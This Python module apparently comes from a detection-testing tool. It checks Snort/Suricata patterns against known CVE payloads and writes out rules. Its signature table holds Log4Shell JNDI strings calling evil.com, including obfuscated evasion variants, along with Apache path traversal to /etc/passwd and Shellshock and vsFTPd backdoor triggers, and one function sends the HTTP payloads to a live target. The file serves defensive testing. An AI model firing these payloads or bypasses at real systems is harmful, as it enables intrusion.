"""
modules/detection_tester.py
Simulates attack payloads against local Snort/Suricata rule sets and tests
whether SIEM-style patterns would fire. Also supports optional live HTTP tests
against a target host (for detection gap validation in lab environments).
"""

import os
import re
import json
import socket
import urllib.request
import urllib.parse
import ssl

# ── Signature Library ─────────────────────────────────────────────────────────
# Each entry: CVE → list of test cases
# test case: {name, payload, protocol, pattern_type, snort_sid_hint}
DETECTION_SIGNATURES = {

    # Log4Shell
    "CVE-2021-44228": [
        {
            "name"        : "Log4Shell JNDI Basic",
            "payload"     : "${jndi:ldap://evil.com/a}",
            "protocol"    : "HTTP",
            "header"      : "User-Agent",
            "snort_pattern": 'content:"${jndi:";',
            "mitre"       : "T1190",
            "bypass_variants": [
                "${jndi:ldap://127.0.0.1:1389/a}",
                "${${::-j}${::-n}${::-d}${::-i}:ldap://evil.com/a}",
                "${jndi:${lower:l}${lower:d}a${lower:p}://evil.com/a}",
            ],
        },
        {
            "name"        : "Log4Shell JNDI RMI",
            "payload"     : "${jndi:rmi://evil.com/exploit}",
            "protocol"    : "HTTP",
            "header"      : "X-Api-Version",
            "snort_pattern": 'content:"jndi:rmi";',
            "mitre"       : "T1190",
            "bypass_variants": [],
        },
    ],

    # Apache Path Traversal
    "CVE-2021-41773": [
        {
            "name"        : "Apache 2.4.49 Path Traversal",
            "payload"     : "/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd",
            "protocol"    : "HTTP",
            "header"      : "GET",
            "snort_pattern": 'content:".%2e/"; pcre:"/\\.%2e\\/.*etc\\/passwd/i";',
            "mitre"       : "T1083",
            "bypass_variants": [
                "/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd",
            ],
        },
    ],

    # Shellshock
    "CVE-2014-6271": [
        {
            "name"        : "Shellshock Basic",
            "payload"     : "() { :; }; echo Content-Type: text/plain; echo; echo 'SHELLSHOCK'",
            "protocol"    : "HTTP",
            "header"      : "User-Agent",
            "snort_pattern": 'content:"() {"; content:":;";',
            "mitre"       : "T1059.004",
            "bypass_variants": [],
        },
    ],

    # Heartbleed
    "CVE-2014-0160": [
        {
            "name"        : "Heartbleed TLS Heartbeat",
            "payload"     : "TLS heartbeat request (18 03 02 00 03 01 40 00)",
            "protocol"    : "TLS",
            "header"      : "N/A",
            "snort_pattern": 'content:"|18 03|"; byte_test:1,=,1,5;',
            "mitre"       : "T1040",
            "bypass_variants": [],
        },
    ],

    # EternalBlue
    "CVE-2017-0144": [
        {
            "name"        : "EternalBlue SMB Negotiation",
            "payload"     : "SMBv1 Trans2 SESSION_SETUP (malformed)",
            "protocol"    : "SMB",
            "header"      : "N/A",
            "snort_pattern": 'content:"|ff 53 4d 42|"; byte_test:1,=,0x72,4;',
            "mitre"       : "T1210",
            "bypass_variants": [],
        },
    ],

    # Tomcat Ghostcat
    "CVE-2020-1938": [
        {
            "name"        : "Ghostcat AJP Request",
            "payload"     : "AJP/1.3 FORWARD_REQUEST to /WEB-INF/web.xml",
            "protocol"    : "AJP",
            "header"      : "N/A",
            "snort_pattern": 'content:"|12 34 00|"; byte_test:1,=,0x02,0;',
            "mitre"       : "T1190",
            "bypass_variants": [],
        },
    ],

    # vsFTPd Backdoor
    "CVE-2011-2523": [
        {
            "name"        : "vsFTPd 2.3.4 Backdoor Trigger",
            "payload"     : "USER user:)\r\nPASS pass\r\n",
            "protocol"    : "FTP",
            "header"      : "N/A",
            "snort_pattern": 'content:"USER "; content:":)"; within:50;',
            "mitre"       : "T1078",
            "bypass_variants": [],
        },
    ],

    # SambaCry
    "CVE-2017-7494": [
        {
            "name"        : "SambaCry Pipe Upload",
            "payload"     : "SMB named pipe write to writable share + load shared library",
            "protocol"    : "SMB",
            "header"      : "N/A",
            "snort_pattern": 'content:"|fe 53 4d 42|"; content:"IPC$";',
            "mitre"       : "T1021.002",
            "bypass_variants": [],
        },
    ],
}

# ── Snort / Suricata Rule Stubs (saved to signatures/) ───────────────────────
SNORT_RULE_TEMPLATE = (
    'alert {proto} any any -> any any '
    '(msg:"{cve_id} - {name}"; '
    '{pattern} '
    'classtype:attempted-admin; '
    'sid:{sid}; rev:1;)'
)


def _get_tests_for_cves(cve_ids):
    """Collect all test cases for the given CVE list."""
    tests = []
    for cid in cve_ids:
        for t in DETECTION_SIGNATURES.get(cid, []):
            tests.append({**t, "cve_id": cid})
    return tests


def _simulate_snort_match(test):
    """
    Simulate whether a Snort rule pattern would fire on the payload.
    This is a regex-based simulation — not real packet inspection.
    Returns: True if pattern would likely fire, False otherwise.
    """
    pattern_str = test.get("snort_pattern", "")
    payload     = test.get("payload", "")

    # Extract content strings from Snort rule syntax
    content_matches = re.findall(r'content:"([^"]+)"', pattern_str)
    hex_matches     = re.findall(r'content:"\|([^|]+)\|"', pattern_str)
    pcre_matches    = re.findall(r'pcre:"([^"]+)"', pattern_str)

    hits = 0
    for cm in content_matches:
        # Skip hex patterns here
        if cm.startswith("|"): continue
        if cm.lower() in payload.lower():
            hits += 1

    for pm in pcre_matches:
        try:
            if re.search(pm.strip("/i").split("/")[0], payload, re.IGNORECASE):
                hits += 1
        except re.error:
            pass

    required = max(1, len(content_matches) // 2)
    return hits >= required


def _test_live_http(target, test, timeout=5):
    """
    Optionally send the payload to a live target HTTP service.
    Only for HTTP-protocol tests in controlled lab environments.
    Returns response code or None.
    """
    if test["protocol"] != "HTTP" or not target:
        return None

    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode    = ssl.CERT_NONE

    for scheme in ["http", "https"]:
        try:
            url     = f"{scheme}://{target}{test['payload']}"
            headers = {"User-Agent": "Mozilla/5.0"}
            if test["header"] not in ("GET", "N/A"):
                headers[test["header"]] = test["payload"]
                url = f"{scheme}://{target}/"

            req  = urllib.request.Request(url, headers=headers)
            resp = urllib.request.urlopen(req, timeout=timeout, context=ctx)
            return resp.status
        except Exception:
            pass
    return None


def _generate_snort_rule(test, sid_base=9000000):
    """Generate a Snort rule string for a test case."""
    proto_map = {"HTTP": "tcp", "FTP": "tcp", "SMB": "tcp",
                 "TLS": "tcp", "AJP": "tcp"}
    proto = proto_map.get(test["protocol"], "tcp")
    sid   = sid_base + abs(hash(test["name"])) % 100000
    return SNORT_RULE_TEMPLATE.format(
        proto   = proto,
        cve_id  = test["cve_id"],
        name    = test["name"],
        pattern = test.get("snort_pattern", ""),
        sid     = sid,
    )


def run_detection_tests(cve_data, banner_match, target, session_dir):
    """
    Run all detection tests for discovered CVEs.
    Returns list of test result dicts.
    """
    cve_ids = []
    if cve_data.get("cve_id"):
        cve_ids.append(cve_data["cve_id"])
    cve_ids += banner_match.get("matched_cves", [])
    cve_ids  = list(dict.fromkeys(cve_ids))

    tests   = _get_tests_for_cves(cve_ids)
    results = []
    rules   = []

    if not tests:
        print("  [!] No detection signatures available for found CVEs.")
        print(f"  [>] Covered CVEs: {list(DETECTION_SIGNATURES.keys())}")
        return results

    print(f"  [>] {len(tests)} test case(s) to evaluate\n")

    for t in tests:
        snort_fires = _simulate_snort_match(t)
        live_code   = _test_live_http(target, t) if target else None
        rule        = _generate_snort_rule(t)
        rules.append(rule)

        detected = snort_fires
        bypasses = t.get("bypass_variants", [])

        bypass_results = []
        for bv in bypasses:
            bv_test  = {**t, "payload": bv}
            bv_fires = _simulate_snort_match(bv_test)
            bypass_results.append({
                "payload" : bv,
                "detected": bv_fires,
            })

        evasion_possible = any(not b["detected"] for b in bypass_results)

        status_str = "DETECTED" if detected else "NOT DETECTED"
        evade_str  = " | EVASION POSSIBLE" if evasion_possible else ""
        print(f"  [{'+' if detected else '!'}] {t['name']} ({t['cve_id']}) → {status_str}{evade_str}")

        results.append({
            "cve_id"           : t["cve_id"],
            "test_name"        : t["name"],
            "payload"          : t["payload"],
            "protocol"         : t["protocol"],
            "mitre_technique"  : t["mitre"],
            "snort_pattern"    : t["snort_pattern"],
            "snort_fires"      : snort_fires,
            "live_response"    : live_code,
            "detected"         : detected,
            "evasion_possible" : evasion_possible,
            "bypass_variants"  : bypass_results,
            "snort_rule"       : rule,
        })

    # Save Snort rules to signatures/
    rules_path = os.path.join(session_dir, "detection_rules.rules")
    with open(rules_path, "w") as f:
        f.write("# vuln-validator generated Snort/Suricata rules\n")
        f.write("# Review and tune before deploying to production\n\n")
        f.write("\n".join(rules))
    print(f"\n  [>] Snort rules saved to {rules_path}")

    # Save results JSON
    out = os.path.join(session_dir, "detection_results.json")
    with open(out, "w") as f:
        json.dump(results, f, indent=2)
    print(f"  [>] Detection results saved to {out}")

    return results
